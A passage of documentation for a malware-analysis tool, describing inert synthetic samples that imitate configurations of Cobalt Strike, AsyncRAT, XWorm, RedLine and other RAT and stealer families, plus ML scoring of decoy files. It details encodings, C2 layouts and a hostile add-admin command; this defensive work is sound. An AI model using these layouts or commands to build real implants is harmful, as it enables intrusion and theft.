| `c2/cobaltstrike/sample_cs_stager.ps1` | Cobalt Strike | same template (no gzip) around HTTPS stager shapes | stager read from its shellcode: `cdn-update.example.net:443`, URI `/Fctadz` (checksum8 92 = x86 stage), HTTPS from the request flags |
| `c2/cobaltstrike/sample_cs_stager_array.vbs` | Cobalt Strike | VBA payload format: the stager as `Array(-4, -24, …)` with `_` continuations | the number array becomes a binary child (`decrypted_vbscript-number_array_*.bin`; the same for `\xfc\xe8…` C / Python strings, `0xfc,0xe8,…` C# / PowerShell lists, and arrays in Office macros); C2 reads the stager in it |
| `c2/cobaltstrike/sample_cs_artifact_kit.exe` | Cobalt Strike | **Artifact Kit** EXE layout: the stager XOR-ed with a 4-byte key in `.data` behind its header (`[0][length][key][pad]`), plus the kit's named-pipe format | stager to `cdn-update.example.net:443` `/Fctadz`; when the parsers find nothing in the PE, the own decoder finds the key that turns the bytes into a block_api prologue and reads the decoded stager (*Loader: payload XOR-ed with 4-byte key … (Artifact Kit layout)*). A real Artifact Kit sample gave only indicators before |
| `c2/metasploit/sample_msf_https_stager.bin` | Metasploit / Meterpreter | `block_api` prologue + reverse_https shapes | stager to `cdn-update.example.net:443`, URI `/inv/Fct2026_0187` |
| `c2/metasploit/sample_msf_psh_cmd.ps1` | Metasploit / Meterpreter | msfvenom's **psh-cmd** template: the `-ec` flag built at run time (`sv … ec`), the script as a quoted base64 argument, the payload as `[Byte[]]$z = 0x..` behind an **FPU-GetPC encoder stub** (the shikata_ga_nai idiom) | the base64 argument is decoded (*powershell-base64-argument*), the byte array becomes a shellcode child, the stub alone is emulated up to the decoded block_api and the stager reads `cdn-update.example.net:443` (*… decoded by emulation*; *Encoder* in the summary) |
| `c2/cobaltstrike/sample_cs_stager_license.bin` | Cobalt Strike | stager shapes with a malleable stage URI (not checksum8) and the 4-byte **license id** after the host, at the very end | Cobalt Strike stager to `203.0.113.77:80`, watermark `20260613`; the same bytes without the license id are left to Metasploit |
| `c2/cobaltstrike/sample_cs_stager_custom_hash.exe` | Cobalt Strike | x64 loader whose `.text` is an HTTP stager kept as is, built with its own API hashing (no ROR13 block_api up front): stack-align head, `wininet` as an immediate, checksum8 URI (93 = x64), host | stager found in the PE's code → Cobalt Strike HTTP stager, C2 `203.0.113.47`, URI `/FcaS`, x64, API hashing not ROR13 |
| `c2/stealers/sample_stealer_discord_webhook.exe` | Discord-webhook stealer | a token grabber's strings (LevelDB, Discord token regexes, *Login Data*) and an invented Discord webhook | *FacturaGrabber*, kind stealer, the webhook URL as the exfiltration channel (*block / report the webhook, not the domain*) |
| `c2/metasploit/sample_msf_exec_adduser.bin` | Metasploit payload (exec) | `windows/x64/exec` *shapes*: x64 block_api, WinExec's hash, then the command line (inert text between) | *Payload windows/exec (adds a local user)* with the command `net user facturas_sync … /add && net localgroup Administrators …`; no connect-back, the command is the indicator. A real msfvenom exe of this kind came out as a generic *stager with no target* before |
| `c2/remcos/sample_remcos.exe` | Remcos | RC4-encrypted `SETTINGS` RCDATA resource, Remcos 3.x / 4.x layout (27 fields, read by position) | C2 `cdn-update.example.net:2404` (TLS) and `203.0.113.47:2404`, campaign `Factura-2026`, mutex `Rmc-F4C7A1`, install `%AppData%\InvoiceSync\remcos.exe` (hidden), Run value `InvoiceSync`, keylogger to `logs.dat` (encrypted), screenshots every 5 min |
| `c2/remcos/sample_remcos_traces.exe` | Remcos (indicators) | MZ stub with Remcos / Breaking-Security / `Rmc-` / licence strings and no `SETTINGS` resource | indicators only, no C2 |
| `c2/asyncrat/sample_asyncrat.exe` | AsyncRAT | 0.5.8 shape: `Client.Settings` with one static field per setting, set by its `.cctor` (ldstr → stsfld); every value AES-256 + HMAC, PBKDF2 key | the settings **named by their field**: C2 `cdn-update.example.net` / `203.0.113.47` × ports 6606/7707/8808 (the `Delay` 3 is no longer read as a port), version 0.5.8, group, mutex `AsyncMutex_6SI8OkPnk`; **install path** `%AppData%\WinUpdate.exe` and **persistence** (scheduled task *WinUpdate* at logon as admin, else the HKCU Run value); the pinned **server certificate** (CN *AsyncRAT Server*, validity, SHA-1 — links clients of the same server across cases); **builder defaults** flagged (mutex, certificate CN), no attribution. *Per tool*: the own decoder and rat-king-parser |
| `c2/asyncrat/sample_asyncrat_pastebin.exe` | AsyncRAT | 0.5.7B shape, Hosts/Ports `null`, Pastebin set | **dead drop**: the C2 comes from `https://paste.invoice-support.example/raw/Fct0187` at run time (its host is the IOC); options in plain words: anti-analysis, **BDOS** (killing it blue-screens the machine), 10 s delay; no install |
| `c2/asyncrat/sample_asyncrat_traces.exe` | AsyncRAT | same shape, settings encrypted with an unpublished salt (a modified builder) | nothing decrypts → **indicators only** (Anti_Analysis class, AsyncClient assembly, Pastebin setting): no C2, said as such |
| `c2/asyncrat/sample_asyncrat_venom.exe` | VenomRAT | AsyncRAT fork: its own PBKDF2 salt set in the `Aes256` class (`Salt = Encoding.UTF8.GetBytes("…")`) and underscored settings names (`H_osts`, `P_orts`, `M_TX`) | the salt is read from the IL → 11 settings decrypted and named: C2 `cdn-update.example.net` / `203.0.113.47` on 4449, mutex, version |
| `c2/quasar/sample_quasar.exe` | QuasarRAT | 1.4 shape: `Quasar.Client.Config.Settings` set by its `.cctor`, AES-256 + HMAC, plain ENCRYPTIONKEY; reconnect delay, flags and install folder (`Environment.SpecialFolder`) as **constants** (`ldc.i4 → stsfld`), as the real builder leaves them | settings **named by their field**: C2 `cdn-update.example.net:4782`, `203.0.113.47:4782` (host and port split from HOSTS), version 1.4.1, tag, mutex; install `%AppData%\SubDir\Client.exe` (hidden), persistence by the startup name, keylogger with its log folder, reconnect delay; the pinned certificate; Quasar **builder defaults** flagged (tag *Office04*, *Client.exe*, *Quasar Client Startup*, the `QSR_MUTEX_` pattern, certificate CN) |
| `c2/quasar/sample_quasar_library.exe` | QuasarRAT | 1.4 merged with a big library: a BouncyCastle-like constants class (90 hex strings, which look encrypted) comes before the settings | the settings class still chosen and decrypted: C2 `cdn-update.example.net:4782`, `203.0.113.47:4782`, mutex, tag, certificate |
| `c2/quasar/sample_quasar_fork.dll` | QuasarRAT (fork) | every name changed, no AES: the settings `.cctor` passes each value (letter pairs A–P, XOR 0x5A) to a decoder of its own; Quasar's message layer still there (`*.Common.Messages` with `IMessage` / `TypeRegistry`) | **.NET** runs the decoder (CIL emulation, *string decoder*); **C2** — QuasarRAT fork, medium: C2 `203.0.113.47:4782`, mutex `Global\FctMtx_0187_q7Lz`, install name, version \| tag, key |
| `c2/njrat/sample_njrat.exe` | njRAT | plain .NET settings strings | `cdn-update.example.net:5552`, campaign `Factura_2026`, version `0.7d`, `Server.exe` in `TEMP`, splitter `\|'\|'\|` |
| `c2/njrat/sample_njrat_custom_split.exe` | njRAT | custom splitter `\|S2026\|`, none of the classic marker strings | recognised by its command names (`ll`, `inv`, `ret`, `Ex`, `PLG`, `osk`, `pl`) next to host and port: C2 `cdn-update.example.net:5552`, splitter, commands |
| `c2/protected/sample_protected_koivm.exe` | (protected) | a .NET client as **KoiVM** leaves it: no settings in clear, only the virtualizer's own strings | **C2**: no configuration, and a *Protected* banner says why — *KoiVM: its code runs inside a virtual machine of the protector, so the configuration cannot be read statically*. Also in the Markdown export. Real AsyncRAT / RedLine (KoiVM) and XWorm (Themida) samples showed nothing before |
| `c2/xworm/sample_xworm.exe` | XWorm | .NET settings, AES-256-ECB with key from the mutex | `cdn-update.example.net` and `203.0.113.47` on port 7000, splitter `<Xwormmm>`, `USB.exe`, mutex `Kz3FvP9qLmX2bWsA` |
| `c2/xworm/sample_xworm_named.exe` | XWorm | XWorm 5.x settings class (`XClient.Settings`, `.cctor` ldstr → stsfld), AES-256-ECB with MD5(mutex) | C2 `invoice-sync.example.net:7000` and `203.0.113.47:7000`, group `Factura-2026`, install `%AppData%\InvoiceSync.exe` (task / Run / Startup), USB `USB.exe`, keylog `%Temp%\Log.tmp`, made-up Telegram token / chat (marked sensitive) |
| `c2/xworm/sample_xworm_pool.exe` | XWorm | XWorm 7.x shape: **no string in #US**, every literal in one static `char[]` pool that `Str::Get(offset, length, key)` XORs into a `StringBuilder`; the settings class (fields `a1` … `a13`) calls it from its `.cctor`, values AES-256-ECB with MD5(mutex) | **.NET**: the strings decoded by the CIL emulation (*string decoder*). **C2** `factura-sync.example.net:7000` and `203.0.113.47:7000`, version 7.1, splitter `<Xwormmm>`, USB `USB.exe`, mutex `Pw4HcN8sZt2QyLb6`, made-up Telegram token |
| `c2/xworm/sample_xworm_traces.exe` | XWorm (indicators) | .NET stub with XWorm names and splitter, nothing encrypted | indicators only, no C2 |
| `c2/agenttesla/sample_agenttesla.exe` | AgentTesla-like stealer | exfiltration channel in clear + browser / mail credential paths | SMTP `mail.billing-portal.example:587`, accounts, Telegram-style bot token and chat id on `api.telegram-relay.example` |
| `c2/redline/sample_redline.exe` | RedLine Stealer | .NET strings: base64 → XOR key `Ombudsman` → base64 | `cdn-update.example.net:7712`, `203.0.113.47:7712`, build `Factura_2026` |
| `c2/redline/sample_redline_named.exe` | RedLine Stealer | `EntryPoint` settings class (IP / ID / Message / Key, `.cctor` ldstr → stsfld), base64 + XOR + base64 | panel `panel.invoice-sync.example:7712` and `203.0.113.47:7712`, build ID `Factura_2026`, fake error message, key `Pedestal` (looks like base64) |
| `c2/redline/sample_redline_traces.exe` | RedLine Stealer (indicators) | .NET stub with RedLine names and the WCF channel, nothing encrypted | indicators only, no C2 |
| `c2/snakekeylogger/sample_snake_hosting.exe` | Snake Keylogger | DES-ECB with MD5(key)[:8]; the SMTP server is a shared-hosting name, not `smtp.` / `mail.` | C2 `cp-host7.hosting-panel.example` (SMTP 587), user `factura.envio@billing-portal.example`, password (made up), mail to `recepcion.0187@mail-box.example.org` |
| `c2/snakekeylogger/sample_snake_keylogger.exe` | Snake Keylogger | .NET strings DES-ECB, key MD5(string) | SMTP `mail.billing-portal.example:587`, sender / recipient accounts |
| `c2/snakekeylogger/sample_snake_telegram.exe` | Snake Keylogger | DES-ECB strings, Telegram + FTP channel | made-up bot token and chat ID, `ftp://ftp.invoice-sync.example/logs/` with user / password (marked sensitive) |
| `c2/snakekeylogger/sample_snake_traces.exe` | Snake Keylogger (indicators) | .NET stub with the banner, DES / MD5 / SMTP types and a browser path, nothing encrypted | indicators only, no C2 |
| `c2/raccoon/sample_raccoon_v2.exe` | Raccoon Stealer v2 | strings base64 + RC4 with a plain key | C2 `http://203.0.113.47/` and `https://cdn-update.example.net/`, key `edinayarossiya2026`, request fields, user agent, config ID `5c1d9a7e…7e25`, browser-DLL traces |
| `c2/raccoon/sample_raccoon_traces.exe` | Raccoon Stealer v2 (indicators) | native stub with the request fields and browser DLL / wallet names in clear | indicators only, no C2 |
| `c2/warzone/sample_warzone.exe` | Warzone / AveMaria | `.bss` = key length + RC4 key + RC4(config), version string, UAC-bypass moniker and `_rptls` key | C2 `cdn-update.example.net:5200`, version 1.60, raw options `010001` |
| `c2/warzone/sample_warzone_traces.exe` | Warzone / AveMaria (indicators) | native stub with the Warzone strings and no `.bss` | indicators only, no C2 |
| `c2/stealc/sample_stealc.exe` | StealC | strings base64 + RC4 with a key that also looks like base64 | C2 `http://203.0.113.47/3b8f2e6a9c1d4f70.php` (host + gate), key, browser-DLL traces |
| `c2/stealc/sample_stealc_v2.exe` | StealC | v2 (2025): base64 + RC4 (key in the binary), a JSON protocol instead of the `.php` gate | C2 `http://203.0.113.47`, the key, a probable build ID, the tasks it accepts (`steal_steam`, `take_screenshot`, `loader_id`…) and the protocol's keys |
| `c2/stealc/sample_stealc_v2_keyless.exe` | StealC | v2 whose RC4 key is not stored as text; the C2 an IPv4 written as one number (`http://3405803823:80/`) | the shared keystream recovered from the strings every build carries (DLL / API names, the base64 alphabet) → C2 `203.0.113.47`, build ID, tasks |
| `c2/vidar/sample_vidar.exe` | Vidar | strings base64 + RC4; the C2 comes from dead drops | dead drops `https://t.me/facturas_canal26` and a Steam profile (no C2 in the file: open them with a network check) |
| `c2/vidar/sample_vidar_plain.exe` | Vidar | an unpacked build: strings in clear — dead drops next to the build's markers (`information.txt`, `Work Dir: In memory`, `build_id`, `Soft: WinSCP`…), its 32-hex profile key and user agent | dead drops `https://t.me/facturas_canal26` and `https://steamcommunity.com/profiles/76561199000000003`, the user agent, the markers; finding **high** (dead drop) |
| `c2/lumma/sample_lumma.exe` | Lumma Stealer | each domain base64 with its own 32-byte XOR key; `lid=`, `act=recive_message`, `TeslaBrowser/5.5`; a Steam profile in clear | C2 `factura-cdn.example`, `pago-seguro.example`, `visor-docs.example`, Steam fallback |
| `c2/bruteratel/sample_brc4_badger.bin` | Brute Ratel C4 (badger) | raw badger: configuration base64 + RC4 with the builder's default key | C2 `cdn-update.example.net:443`, URIs `/api/v2/factura`, `/content.php`, user agent |
| `c2/havoc/sample_havoc_demon.exe` | Havoc (Demon) | the Demon's configuration buffer in `.data` | C2 `https://cdn-update.example.net:443` and `https://203.0.113.47:8443`, POST, URIs, user agent, sleep 5 s / jitter 15 %, spawn-to notepad, NtCreateThreadEx |
| `c2/pure/sample_pure.exe` | Pure family (PureHVNC) | .NET; settings protobuf → GZip → base64 in the user strings | C2 `cdn-update.example.net:56001`, numbered protobuf fields |
| `c2/family-yara/sample_family_yara.exe` | *FacturaLoader (sample)* — family YARA | Inert PE with the marker of DocuTraceX's built-in family rule (`DTX-SAMPLE-FAMILY-YARA` + `FacturaLoader`) and an invoice URL. The C2 analysis names the family by YARA with nothing downloaded: *c2:facturaloader* (high), *identified by YARA (DocuTraceX built-in)*, no configuration. With the CAPE / ditekSHen rule sets downloaded, real families are named the same way. |
| `c2/sliver/sample_go_sliver_like` | Sliver (Go) | pclntab names the Sliver implant packages (`sliverpb`, `transports/mtls`) — names only, nothing of Sliver runs | none held: *indicators* (framework, Go version, module); C2 works with or without the Go module |
| `c2/darkgate/sample_darkgate.bin` | DarkGate | base64 with a custom alphabet (MZ + text stub) | `http://cdn-update.example.net:2351`, `http://203.0.113.47:2351` (medium) |
| `c2/darkcloud/sample_darkcloud_vb6.exe` | DarkCloud (VB6) | VB6 string constants (BSTR pool) in the builder's order; the version and the bot token RC4-encrypted with a key per string (hex + key); FTP and panel left as placeholders | Telegram bot `7000000187:AA…` (chat `100200300`), SMTP `smtp.billing-portal.example:587` (SSL, `facturas@billing-portal.example` → `cuentas@billing-portal.example`), *channels not set: FTP, Panel*, install `…\\Templates\\factura_sync.exe` + RunOnce, VB project path, what it steals (high) |
| `c2/darkcloud/sample_darkcloud_variant.exe` | DarkCloud (VB6), unknown build | no version string, no builder placeholders, the settings in another order | *Recognised by structure* (VB6, CDO mail, keystrokes / clipboard, browser / card / FTP-client data); values named by their shape: SMTP `smtp.billing-portal.example:587` (SSL, `facturas@billing-portal.example` / `Factura0187!` → `cuentas@billing-portal.example`), FTP `ftp://files.billing-portal.example/up/` (medium) |

**Cobalt Strike, in depth.** Every configuration says whether it is complete
(*configuration*), *partial*, or only *indicators* — traces such as the artifact
kit pipe format `MSSE-%d-server`, `msagent_%x` / `postex_%04x`, `beacon.x64.dll`
or the PowerShell template (`$var_code`, `-bxor 35`), reported with low
confidence, without C2, and dropped when the same case has the real
configuration. Besides the C2, the card shows the beacon's **DNS channel**,
**process injection** (execute methods, allocator, permissions, transforms),
**evasion** (sleep mask, syscalls, Beacon Gate, proxy, kill date),
**guardrails** (the user / computer / domain it is keyed to, with the value
dissect.cobaltstrike recovers — who it was built for), **peer-to-peer** beacons,
the team server's **RSA public key**, domain fronting (Host header ≠ C2 host),
IDN hosts in punycode, and per tool (1768.py / dissect) the raw view and the
rebuilt malleable profile.

**Extractor contract.** Every registered extractor (Cobalt Strike, Remcos,
AsyncRAT / DcRAT / Quasar, Metasploit, the .NET RATs and stealers) runs on every
object and reports *extracted*, *partial*, *indicators*, *not found*, *not
applicable*, *unsupported* or *error* — the **Extractors** sub-tab lists them
with their version, formats and fields, and the counts of the run. Each run has
an id; what every tool printed for every object (1768.py's JSON and text
reports, dissect.cobaltstrike's output, the built-in readers' results) is
stored as **RAW** under `results/c2_runs/<run>/` and never overwritten (the card
links it). Each configuration also has **normalized fields**: value, type,
status (*extracted* / *decrypted* / *inferred* / *conflicting* when the two
Cobalt Strike tools disagree), which tool read it, confidence, run and RAW
reference. **Re-interpret the RAW** re-reads a run with the current parsers
without running anything again (earlier interpretations kept). Configurations
that share an **RSA public key** (same team server), a **C2 host** or a
**watermark** with another case are linked under *Seen in other cases*. A
beacon DLL embedded in a loader / dropper / dump (reflective `MZARUH` / `MZRE`
head, sRDI) is carved and read when the whole file gives nothing.
| `c2/nanocore/sample_nanocore.exe` | NanoCore | type names (identification only) | family identified; settings encrypted in a resource, not decrypted (a medium finding) |

Analyse any of them (or the whole `c2/` folder, or one family's sub-folder, zipped) and open **C2 / Beacons**:
each configuration is already a finding, its C2 values are in **IOCs** (ready to
Check), and once you mark it, it appears in the report's *C2 / implant
configurations* section and in **Export CSV**.

## Machine Learning tab (EMBER2024)

The ML samples (in their type folders of `samples.zip`: `windows-pe/`, `dotnet/`, `linux-elf/`, `android/`, `pdf/`) are at least **three per EMBER2024
model**: for each type, "malicious-looking" ones from the invoice story plus a
**clean control**. All of them are inert: the only code is a `ret` (or an IL
`ret`), the payloads are random bytes, and the indicators are `*.example` /
RFC 5737. They are built by `ml_samples()` in `scripts/make_samples.py` with the
small builders in `scripts/binkit.py` (PE32/PE32+ with imports, exports, Rich
header, debug directory, version resource, .NET metadata; ELF64; APK).

| Sample | Model | Score | Result | What it carries |
| --- | --- | --- | --- | --- |
| `windows-pe/sample_win32_downloader.exe` | Win32 | 0.999 | above | `URLDownloadToFileA` / WinINet / `WinExec`, Run key, double-extension name, high-entropy `.data` |
| `windows-pe/sample_win32_injector.exe` | Win32 | 1.000 | above | `OpenProcess` → `VirtualAllocEx` → `WriteProcessMemory` → `CreateRemoteThread`, `SeDebugPrivilege`, W+X sections |
| `windows-pe/sample_win32_invoice_calc.dll` | Win32 | 0.155 | below (control) | GUI/CRT imports, version resource, manifest, Rich header, PDB path, relocations, correct checksum |
| `windows-pe/sample_win64_keylogger.exe` | Win64 | 0.996 | above | `SetWindowsHookExW`, `GetAsyncKeyState`, clipboard, WinINet POST, Run key |
| `windows-pe/sample_win64_packed_loader.exe` | Win64 | 1.000 | above | `UPX0`/`UPX1` sections, W+X, high entropy, only `LoadLibrary`/`GetProcAddress`/`VirtualProtect` |
| `windows-pe/sample_win64_invoice_sync.dll` | Win64 | 0.013 | below (control) | ordinary DLL: exports, CRT/registry imports, version, Rich, PDB, relocations |
| `dotnet/sample_dotnet_stealer_ml.exe` | .NET | 0.998 | above | metadata/user strings: browser `Login Data`, `ProtectedData.Unprotect`, Telegram-style upload, Run key |
| `dotnet/sample_dotnet_loader_ml.exe` | .NET | 1.000 | above | `Assembly.Load` / `FromBase64String` / AES / GZip and a 24 KB encrypted managed resource |
| `dotnet/sample_dotnet_invoice_tool.dll` | .NET | 0.038 | below (control) | WinForms invoice calculator class library, version resource |
| `pdf/sample_pdf_openaction_js.pdf` | PDF | 0.998 | above | obfuscated JavaScript in `/OpenAction` |
| `pdf/sample_pdf_launch_embedded.pdf` | PDF | 0.983 | above | `/Launch cmd.exe` + an embedded `factura.exe` (MZ stub, scored too as a nested row) |
| `pdf/sample_pdf_invoice_clean.pdf` | PDF | 0.002 | below (control) | plain one-page invoice |
| `linux-elf/sample_elf_miner` | ELF | 0.998 | above | `stratum+tcp://` pool, xmrig-style options, cron persistence, high-entropy `.data` |
| `linux-elf/sample_elf_backdoor` | ELF | 1.000 | above | reverse shell to `203.0.113.47:4444`, `authorized_keys`, `chattr +i`, encrypted config blob |
| `linux-elf/sample_elf_invoice_sync` | ELF | 0.000 | below (control) | CLI tool strings, `libsqlite3` |
| `android/sample_apk_overlay_banker.apk` | APK | 0.930 | above | accessibility + overlay + SMS permissions, `DexClassLoader`, root checks, stored encrypted `assets/payload.dat` |
| `android/sample_apk_invoice_scanner.apk` | APK | 0.036 | below (control) | camera + internet only |
| `android/sample_invoice_viewer.apk` | APK | 0.004 | below | SMS permissions, but a tiny stub: shows that the score is **not** a verdict |

Notes:

- **Tiny synthetic files are not real programs**, so these scores show what the
  models react to rather than how they perform on real software. Two examples:
  - Small `.exe` stubs with no compiler traces score high even when clean.
    The clean controls are therefore DLLs with the usual MSVC traces.
  - The APK model on a 20 KB stub moves a lot with the random payload bytes
    (0.15–0.93 across seeds).
- In practice, open the sample in the tab, look at **Why** (feature blocks and
  top features), and mark the result yourself.
- **Report and CSV:** analyse those samples (or a ZIP of them), mark a result (e.g. the
  keylogger as *True positive*), then open **Reports** — the *Machine Learning*
  section lists every object with its score, verdict, hints and mark — or press
  **Export CSV** in the Machine Learning tab (one row per object).

Every other binary / PDF of the sample set is scored too. For example:

| Sample | Model | Score | Result |
| --- | --- | --- | --- |
| `windows-pe/sample_packed.exe` | Win64 | 0.990 | above threshold (packer sections, W+X, no imports) |
| `pdf/sample.pdf` | PDF | 0.999 | above threshold (JavaScript in the PDF) |
| `windows-pe/sample_lief_helper.dll` | Win64 | 0.044 | below threshold |
| `windows-pe/sample_bloated_invoice.exe` | Win64 | 0.167 | below threshold (the padding is not malicious by itself; its debloated child is scored too) |
| `windows-pe/sample_pyinstaller.exe` | Win32 | 0.270 | below threshold |

Inside archives (`sample_dropper_bundle.zip`, the ISO, the CAB…) each embedded
binary/PDF gets its own row. Results are **not findings until marked**.


**Extras on every scored object:**
- **Similar objects in your other cases** — the trees of the model route both files
  to the same leaves (share of trees). Analyse `make_samples.dotnet_stealer_exe()`
  in one case and `make_samples.dotnet_bitmap_loader_exe(make_samples.dotnet_stealer_exe())`
  in another: the hidden stage shows *100 % like … (case …) · same file*; the
  `.NET` loader sample shows its siblings (same builder, other literals) as close
  but not the same file. The index lives in `<cases>/.ml_index/`.
- **Unusual for the model** — when ≥ 5 % of the 200 features the model relies on
  most are unlike both malware and goodware of EMBER2024 (absent where > 97 % have
  them, present where < 1 % do, beyond both 99th percentiles), the score is flagged
  as less reliable. Real PEs measured 0–1 %; the inert `.NET` stubs of the samples ~7 %
  (they are flagged — as they should be).
- **Highest score of the case** at the top of the tab, and whether it comes from a
  stage (the loader often looks innocent; the hidden stage does not).

## Validating with real samples (`scripts/validate_samples.py`)

`python scripts/validate_samples.py <folder | file.zip> --expected expected.csv --out validation`
runs the full static pipeline (plus C2) over every sample — zips with the
`infected` password are opened in memory — and writes `validation.md / .csv /
.json`: one row per sample with the C2 configuration found, the engines'
agreement, each extractor's status, Go / .NET identification, findings, IOCs and
time. `expected.csv` (`name_or_sha256,family`) marks each row OK / MISS / OTHER
and totals them per family. Try it on the inert samples above; the real ones are
for the validation phase. Nothing in a sample is ever run.
